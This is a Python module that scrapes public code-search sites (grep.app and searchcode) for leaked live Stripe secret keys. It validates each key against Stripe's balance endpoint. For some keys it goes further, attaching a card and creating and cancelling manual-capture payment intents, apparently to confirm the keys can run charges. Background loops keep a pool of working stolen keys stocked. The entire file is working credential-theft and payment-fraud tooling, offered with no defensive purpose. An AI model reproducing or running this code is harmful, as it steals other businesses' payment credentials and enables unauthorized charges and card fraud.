import asyncio, html, logging, random, re, time
import config as C, keys, http_client

log = logging.getLogger("harvest")
KEY_RE = re.compile(r"\b(sk_live_[0-9a-zA-Z]{20,99})\b")
_boot = asyncio.Lock()
_last = 0.0

QUERIES = ["sk_live_", "sk_live_51", "sk_live_51H", "sk_live_51K", "sk_live_51M",
           "sk_live_51N", "sk_live_51P", "sk_live_51Q", "STRIPE_SECRET_KEY",
           "STRIPE_SECRET"]

def _extract(text):
    text = html.unescape(re.sub(r"<[^>]+>", " ", text or ""))
    return set(KEY_RE.findall(text))

async def _grepapp(page, q, direct=False):
    try:
        r = await http_client.req("GET", "https://grep.app/api/search",
                                  params={"q": q, "page": page}, timeout=15, direct=direct)
        if r.status != 200: return set()
        j = await r.json()
    except Exception:
        return set()
    out = set()
    for h in (j.get("hits") or {}).get("hits") or []:
        c = h.get("content") or {}
        out |= _extract(c.get("snippet", ""))
        for line in (c.get("lines") or {}).values():
            out |= _extract(line)
    return out

async def _searchcode(page, direct=False):
    try:
        r = await http_client.req("GET", "https://searchcode.com/api/codesearch_I/",
                                  params={"q": "sk_live_", "per_page": 100, "p": page},
                                  timeout=15, direct=direct)
        if r.status != 200: return set()
        j = await r.json()
    except Exception:
        return set()
    out = set()
    for res in j.get("results", []):
        for line in (res.get("lines") or {}).values():
            out |= _extract(line)
    return out

async def _light(key):
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance",
                                  headers={"Authorization": f"Bearer {key}"}, timeout=11)
        return r.status in (200, 401)
    except Exception:
        return False

async def _deep(key):
    h = {"Authorization": f"Bearer {key}"}
    try:
        r = await http_client.req("GET", f"{C.STRIPE}/balance", headers=h, timeout=11)
        if r.status != 200: return False
        r = await http_client.req("POST", f"{C.STRIPE}/payment_methods",
                                  data=C.TEST_CARD, headers=h, timeout=15)
        b = await r.json()
        if "error" in b: return False
        p = {"amount": "50", "currency": "usd", "payment_method": b["id"],
             "payment_method_types[]": "card", "confirm": "true",
             "capture_method": "manual", "return_url": C.RETURN_URL}
        r = await http_client.req("POST", f"{C.STRIPE}/payment_intents",
                                  data=p, headers=h, timeout=18)
        b = await r.json()
        if "error" in b: return False
        if b.get("status") == "requires_capture":
            await http_client.req("POST", f"{C.STRIPE}/payment_intents/{b['id']}/cancel",
                                  headers=h, timeout=10)
        return True
    except Exception:
        return False

validate = _light
validate_deep = _deep

async def _candidates(rounds=14, direct=False):
    cand = set(); tasks = []
    for _ in range(rounds):
        tasks.append(_grepapp(random.randint(1, 300), random.choice(QUERIES), direct))
        tasks.append(_searchcode(random.randint(1, 40), direct))
    for r in await asyncio.gather(*tasks):
        cand |= r
    cand -= keys.SEEN
    return list(cand)

async def harvest(limit=200, deep=True, direct=False):
    cand = (await _candidates(14, direct))[:limit]
    if not cand:
        log.info("harvest: 0 candidates")
        return 0

    light = await asyncio.gather(*(_light(k) for k in cand))
    live = [k for k, ok in zip(cand, light) if ok]
    log.info("harvest: %d live / %d cand", len(live), len(cand))
    if not live: return 0

    added = 0
    for k in live:
        if keys.add(k, tier=1): added += 1

    if deep:
        need = max(0, C.MIN_DEEP_KEYS - keys.deep_count())
        probe = live[:max(need * 3, 15)]
        res = await asyncio.gather(*(_deep(k) for k in probe))
        for k, ok in zip(probe, res):
            if ok: keys.promote(k)

    keys.prune()
    log.info("harvest: +%d deep=%d", added, keys.deep_count())
    return added

async def bootstrap(min_keys=1, timeout=120):
    start = time.monotonic()
    while time.monotonic() - start < timeout:
        if len(keys.alive()) >= min_keys: return len(keys.alive())
        try:
            await harvest(250, deep=False, direct=True)
        except Exception as e:
            log.warning("bootstrap: %s", e)
        if len(keys.alive()) >= min_keys: return len(keys.alive())
        await asyncio.sleep(2)
    return len(keys.alive())

async def upgrade():
    while True:
        await asyncio.sleep(90 + random.randint(0, 45))
        try:
            need = C.MIN_DEEP_KEYS - keys.deep_count()
            if need <= 0: continue
            pool = [k for k in keys.alive(1) if k.get("tier", 1) < 2][: need * 4]
            if not pool: continue
            res = await asyncio.gather(*(_deep(k["key"]) for k in pool))
            for k, ok in zip(pool, res):
                if ok: k["tier"] = 2
                else: k["fails"] += 1
            keys.prune()
        except Exception as e:
            log.warning("upgrade: %s", e)

async def ensure(target=None):
    global _last
    target = target or C.MIN_KEYS
    if len(keys.alive()) >= target: return len(keys.alive())
    async with _boot:
        if len(keys.alive()) >= target: return len(keys.alive())
        now = time.monotonic()
        if len(keys.alive()) >= 1 and now - _last < 6: return len(keys.alive())
        _last = now
        await harvest(250, deep=False, direct=len(keys.alive()) == 0)
    return len(keys.alive())

async def revalidate():
    while True:
        await asyncio.sleep(C.REVALIDATE + random.randint(0, 60))
        try:
            pool = list(keys.KEYS)
            if not pool: continue
            res = await asyncio.gather(*(_light(k["key"]) for k in pool))
            for k, ok in zip(pool, res):
                if not ok: k["alive"] = False
            keys.prune()
            if len(keys.alive()) < C.MIN_KEYS: await harvest(250, deep=False)
        except Exception as e:
            log.warning("reval: %s", e)

async def supervisor():
    while True:
        try:
            if len(keys.alive()) < C.MIN_KEYS:
                await harvest(250, deep=False)
            keys.prune()
        except Exception as e:
            log.warning("sup: %s", e)
        await asyncio.sleep(25 + random.randint(0, 15))

async def selftest():
    cand = await _candidates(6, direct=True)
    sample = cand[:5]
    res = await asyncio.gather(*(_light(k) for k in sample)) if sample else []
    return {"candidates": len(cand), "sampled": len(sample), "alive": sum(res)}

__all__ = ["harvest", "bootstrap", "ensure", "revalidate", "supervisor",
           "upgrade", "selftest", "validate", "validate_deep"]